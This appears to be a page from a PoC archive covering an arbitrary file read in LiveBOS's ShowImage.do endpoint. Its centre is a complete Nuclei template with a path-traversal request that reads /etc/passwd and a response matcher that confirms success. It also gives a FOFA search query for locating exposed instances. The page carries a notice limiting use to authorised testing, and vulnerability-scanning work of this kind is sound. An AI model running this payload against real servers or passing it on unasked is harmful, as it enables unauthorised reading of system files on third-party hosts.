---
title: 'livebos-file-read: LiveBOS ShowImage.do - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: LiveBOS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/livebos-file-read.yaml
biupoc_url: https://poc.biu.life/ti/Ac6vWuFImiWrxUiXf5gb8JWUQgqqjd6yoH91FvS9tTHRkil4m_7HyBBVMEq4LsEx8jFo2i6_E2-MSqsNaYR5HTh9RqI8r6DAoaDY6ZbEdxzm2A
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8448
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/LiveBOS-ShowImage.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4949.html
- https://stack.chaitin.com/poc/detail/3478
- https://cn-sec.com/archives/1961404.html
- https://github.com/MzzdToT/HAC_Bored_Writing/blob/main/FileRead/LiveBos_fileread
---

# livebos-file-read: LiveBOS ShowImage.do - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ac6vWuFImiWrxUiXf5gb8JWUQgqqjd6yoH91FvS9tTHRkil4m_7HyBBVMEq4LsEx8jFo2i6_E2-MSqsNaYR5HTh9RqI8r6DAoaDY6ZbEdxzm2A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LiveBOS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An arbitrary file read vulnerability exists in the LiveBOS ShowImage.do interface, which can be exploited to obtain sensitive files from the server.

## PoC

```yaml
id: livebos-file-read

info:
  name: LiveBOS ShowImage.do - Arbitrary File Read
  author: yusakie
  severity: high
  description: |
    An arbitrary file read vulnerability exists in the LiveBOS ShowImage.do interface, which can be exploited to obtain sensitive files from the server.
  reference:
    - https://www.wevul.com/2301.html
  metadata:
    verified: "true"
    max-request: 2
    fofa-query: app="LiveBOS-框架" && body="管理控制台"
  tags: livebos,lfi,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /feed/ShowImage.do;.js.jsp?type=&imgName=../../../../../../../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - contains(body_1, "Power by LiveBOS")
          - regex('root:.*:0', body_2)
          - status_code_2 == 200
        condition: and
# digest: 4a0a0047304502202cf3569808ed0d56add5fa4758cf5717c5e52981990bad63f09906f1566056e20221008f4df45c949f8e1e843975215e64a32f5bf622542e324db3d0808f23f279a37d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_livebos-file-read-livebos-showimage-do-arbitrary-file-read.yaml`](../../pocs/2025/2025_livebos-file-read-livebos-showimage-do-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/livebos-file-read.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8448
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/LiveBOS-ShowImage.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/poc/DVB-2023-4949.html
- https://stack.chaitin.com/poc/detail/3478
- https://cn-sec.com/archives/1961404.html
- https://github.com/MzzdToT/HAC_Bored_Writing/blob/main/FileRead/LiveBos_fileread
